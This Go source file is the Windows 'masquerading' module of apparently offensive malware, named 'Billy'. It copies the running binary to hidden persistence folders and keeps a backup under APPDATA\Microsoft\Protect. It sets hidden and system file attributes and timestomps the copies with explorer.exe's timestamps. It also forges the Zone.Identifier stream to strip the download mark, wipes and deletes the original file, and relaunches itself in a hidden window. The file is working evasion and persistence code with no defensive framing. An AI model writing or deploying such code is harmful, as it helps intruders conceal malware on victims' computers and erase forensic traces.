//go:build windows
// +build windows

package masquerading

import (
	"Billy/pkg/constants"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
)

type windowsMasquerading struct{}

func newMasquerading() Masquerading {
	return &windowsMasquerading{}
}

func (m *windowsMasquerading) MigrateAndHide(originalPath string) error {
	fmt.Println("[*] Stage 2: Migrating to persistent location (Windows)")

	err := os.MkdirAll(constants.PersistenceDir_Windows, 0700)
	if err != nil {
		constants.PersistenceDir_Windows = filepath.Join(os.Getenv("LOCALAPPDATA"), "Microsoft", "Windows", "Caches")
		os.MkdirAll(constants.PersistenceDir_Windows, 0700)
	}

	selfData, err := os.ReadFile(originalPath)
	if err != nil {
		return fmt.Errorf("cannot read self: %w", err)
	}

	tempPath := filepath.Join(constants.PersistenceDir_Windows, constants.PersistenceName_Windows)
	err = os.WriteFile(tempPath, selfData, 0755)
	if err != nil {
		return fmt.Errorf("cannot write copy: %w", err)
	}

	os.Remove(constants.HiddenPath_Windows)
	err = os.Rename(tempPath, constants.HiddenPath_Windows)
	if err != nil {
		os.WriteFile(constants.HiddenPath_Windows, selfData, 0755)
		os.Remove(tempPath)
	}

	m.setFileAttributes(constants.HiddenPath_Windows)
	m.timestomp(constants.HiddenPath_Windows)
	m.writeZoneIdentifier(constants.HiddenPath_Windows)

	if strings.Contains(strings.ToLower(originalPath), "download") ||
		strings.Contains(strings.ToLower(originalPath), "temp") ||
		strings.Contains(strings.ToLower(originalPath), "desktop") {
		m.secureDelete(originalPath)
	}

	backupDir := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Protect")
	os.MkdirAll(backupDir, 0700)
	backupPath := filepath.Join(backupDir, constants.PersistenceName_Windows)
	os.WriteFile(backupPath, selfData, 0755)
	m.setFileAttributes(backupPath)
	m.timestomp(backupPath)

	fmt.Printf("[+] Copied to: %s\n", constants.HiddenPath_Windows)
	fmt.Printf("[+] Backup at: %s\n", backupPath)
	fmt.Println("[*] Respawning from new location...")

	cmd := exec.Command(constants.HiddenPath_Windows)
	cmd.SysProcAttr = &windows.SysProcAttr{
		HideWindow:    true,
		CreationFlags: windows.CREATE_NEW_PROCESS_GROUP,
	}
	cmd.Stdin = nil
	cmd.Stdout = nil
	cmd.Stderr = nil
	cmd.Start()

	time.Sleep(2000 * time.Millisecond)

	return nil
}

func (m *windowsMasquerading) setFileAttributes(path string) {
	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procSetFileAttributes := kernel32.NewProc("SetFileAttributesW")

	ptr, err := windows.UTF16PtrFromString(path)
	if err != nil {
		return
	}

	const (
		FILE_ATTRIBUTE_HIDDEN              = 0x2
		FILE_ATTRIBUTE_SYSTEM              = 0x4
		FILE_ATTRIBUTE_NOT_CONTENT_INDEXED = 0x2000
	)

	attrs := FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM | FILE_ATTRIBUTE_NOT_CONTENT_INDEXED
	procSetFileAttributes.Call(uintptr(unsafe.Pointer(ptr)), uintptr(attrs))
}

func (m *windowsMasquerading) timestomp(path string) {
	systemFile := filepath.Join(os.Getenv("WINDIR"), "explorer.exe")

	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procCreateFile := kernel32.NewProc("CreateFileW")
	procGetFileTime := kernel32.NewProc("GetFileTime")
	procSetFileTime := kernel32.NewProc("SetFileTime")
	procCloseHandle := kernel32.NewProc("CloseHandle")

	srcPtr, _ := windows.UTF16PtrFromString(systemFile)
	srcHandle, _, _ := procCreateFile.Call(
		uintptr(unsafe.Pointer(srcPtr)),
		uintptr(0x80000000),
		uintptr(0x1),
		0,
		uintptr(0x3),
		0,
		0,
	)

	if srcHandle == 0 || srcHandle == ^uintptr(0) {
		return
	}
	defer procCloseHandle.Call(srcHandle)

	var creationTime, lastAccessTime, lastWriteTime windows.Filetime
	procGetFileTime.Call(srcHandle,
		uintptr(unsafe.Pointer(&creationTime)),
		uintptr(unsafe.Pointer(&lastAccessTime)),
		uintptr(unsafe.Pointer(&lastWriteTime)))
	procCloseHandle.Call(srcHandle)

	dstPtr, _ := windows.UTF16PtrFromString(path)
	dstHandle, _, _ := procCreateFile.Call(
		uintptr(unsafe.Pointer(dstPtr)),
		uintptr(0x40000000),
		uintptr(0x1),
		0,
		uintptr(0x3),
		0,
		0,
	)

	if dstHandle == 0 || dstHandle == ^uintptr(0) {
		return
	}
	defer procCloseHandle.Call(dstHandle)

	procSetFileTime.Call(dstHandle,
		uintptr(unsafe.Pointer(&creationTime)),
		uintptr(unsafe.Pointer(&lastAccessTime)),
		uintptr(unsafe.Pointer(&lastWriteTime)))
}

func (m *windowsMasquerading) writeZoneIdentifier(path string) {
	zoneFile := path + ":Zone.Identifier"
	os.WriteFile(zoneFile, []byte("[ZoneTransfer]\nZoneId=0\n"), 0644)
}

func (m *windowsMasquerading) secureDelete(path string) {
	info, err := os.Stat(path)
	if err != nil {
		os.Remove(path)
		return
	}

	size := info.Size()
	zeros := make([]byte, 4096)

	f, err := os.OpenFile(path, os.O_WRONLY, 0)
	if err != nil {
		os.Remove(path)
		return
	}
	defer f.Close()

	for i := int64(0); i < size; i += 4096 {
		f.WriteAt(zeros, i)
	}

	f.Close()
	os.Remove(path)
}
